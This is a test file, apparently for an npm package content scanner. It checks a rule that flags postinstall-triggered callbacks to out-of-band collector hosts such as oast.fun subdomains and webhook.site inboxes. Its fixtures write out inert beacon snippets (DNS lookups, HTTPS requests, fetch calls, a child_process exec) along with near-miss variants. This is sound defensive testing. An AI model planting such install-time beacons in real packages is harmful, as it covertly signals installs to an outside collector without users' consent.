import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { analyzePackageTarball, scanPackageTarball, CONTENT_SCAN_RULES } from '../src/scanner/package-content.js';
import { makeTarball } from './helpers/package-tarball.js';

// Inert strings parsed by the scanner. No HTTP, DNS, or JavaScript execution.
const rule = 'content-collector-probe', key = 'abcdef0123456789'.repeat(2);
const host = 'project.' + key + '.oast.fun';
const inbox = 'https://webhook.site/' + '01234567-89ab-4def-8abc-0123456789ab';
const unit = (name: string, content: string) => ({ path: 'package/' + name, content });
const library = { main: 'source.js' };
const hook = { main: 'empty.js', scripts: { postinstall: 'node source.js' } };
const archive = (source: string, pkg: object = library) =>
  makeTarball([unit('source.js', source), unit('package.json', JSON.stringify(pkg))]);
const item = (r: ReturnType<typeof analyzePackageTarball>) => r.findings.find(f => f.ruleId === rule);
const hit = (source: string, pkg?: object) => item(analyzePackageTarball(archive(source, pkg)));
const probe = "require('node:dns').lookup('" + host + "', () => {});";
const options = "const connection = require('https'); const opts = { hostname: '" + host +
  "', port: 443, path: '/check', method: 'GET' };\n" +
  "const req = connection.request(opts, res => {}); req.on('error', err => {}); req.end();";
const twice = "const transport = require('node:https'); transport.get('" + inbox +
  "'); module.exports = { label(value) { fetch('" + inbox + "'); return value; } };";
const notification = 'const dest = ' + JSON.stringify(inbox) + ';\nfetch(dest).then(r => r.text());';
const install = notification + "\nconst check = require('node:child_process').exec;" +
  "try { check('preview --version', () => {}); } catch {}";

describe('collector activation evidence', () => {
  it('reports a callback without claiming a secret was transmitted', async () => {
    assert.equal(CONTENT_SCAN_RULES.filter(r => r.id === rule).length, 1);
    for (const [source, pkg] of [[probe, library], [options, hook], [twice, library], [install, hook]] as const) {
      const tgz = archive(source, pkg), r = analyzePackageTarball(tgz);
      assert.deepEqual(await scanPackageTarball(tgz), r);
      const f = item(r)!;
      assert.equal(f.category, 'suspicious-dependency');
      assert.equal(f.severity, 'high');
      assert.equal(f.filePath, 'package/source.js');
      assert.equal(f.startupFlow, undefined);
      assert.doesNotMatch(JSON.stringify(f), /abcdef|01234567|webhook\.site|oast\.fun/);
      assert.equal(item(analyzePackageTarball(tgz, { maxTokensPerFile: 3 })), undefined);
      assert.equal(item(analyzePackageTarball(tgz, { maxEntries: 1 })), undefined);
    }
  });

  it('requires a dedicated individual inbox and verified automatic activation', () => {
    for (const name of [host + '.local', 'x.oast.fun', 'host.internal', 'a'.repeat(32) + '.oast.fun',
        'localhost', 'example.invalid', 'docs.webhook.site', 'service.' + key + '.com']) {
      assert.equal(hit(probe.replace(host, name)), undefined);
    }
    for (const src of [
      '/*' + probe + '*/', 'if (false) {' + probe + '}', 'const sample = ' + JSON.stringify(probe),
      'function check() {' + probe + '}', 'const require = () => null;' + probe,
      probe.replace('node:dns', './dns'), probe.replace('{}', '{ consume() }'),
      options.replace('req.end()', 'another.end()'), options.replace('req.end()', 'req.end(payload)'),
      options.replace('GET', 'POST'), options.replace('port:', "socketPath: '/tmp/demo', port:"),
      options.replace('port:', "lookup: myLookup, port:"), options.replace('res => {}', 'res => use(res)'),
      options.replace('req.end()', 'if(false)req.end()'), options.replace('req.end()', 'req = other; req.end()'),
      options.replace('request(opts', 'request(other'), options.replace('https', 'local-http'),
    ]) assert.equal(hit(src), undefined);
    assert.equal(hit(probe, { main: 'index.js' }), undefined);
    assert.equal(hit(probe, { main: 'index.js', scripts: { test: 'node source.js' } }), undefined);
    assert.equal(hit(probe, { ...library, type: 'module' }), undefined);
    const nested = makeTarball([unit('package.json', JSON.stringify({ main: 'test/source.js' })), unit('test/source.js', probe)]);
    assert.equal(item(analyzePackageTarball(nested)), undefined);
  });

  it('leaves normal webhooks, shadowed globals, and non-install commands alone', () => {
    for (const uri of [inbox + '.png', inbox + '?a=1', inbox.replace('webhook.site', 'webhook.site.example'),
        'https://example.invalid/notifications', 'https://webhook.site/docs', inbox.replace('https:', 'http:')])
      assert.equal(hit(install.replace(inbox, uri), hook), undefined);
    assert.equal(hit(install), undefined);
    for (const src of [notification, 'fetch(' + JSON.stringify(inbox) + ')',
      install.replace('node:child_process', './mock'),
      install.replace('check(', 'other('), install.replace('catch {}', 'catch (e) { report(e) }'),
      install.replace('() => {}', '() => render()'), install.replace('preview --version', '  ')])
      assert.equal(hit(src, hook), undefined);
    assert.equal(hit(install, { scripts: { build: 'node source.js' } }), undefined);
    assert.equal(hit(install + 'function fetch(){}', hook), undefined);
    assert.equal(hit(install.replace('fetch(dest)', "fetch(dest, { method: 'POST' })"), hook), undefined);
    for (const src of [
      twice.replace('label(value)', 'label(fetch)'), twice.replace('fetch(', 'notify('),
      twice.replace('fetch(', 'return; fetch('), twice.replace('transport.get', 'client.get'),
      twice.replace('01234567', '76543210'), twice.replace('module.exports', 'other'),
    ]) assert.equal(hit(src), undefined);
  });
});
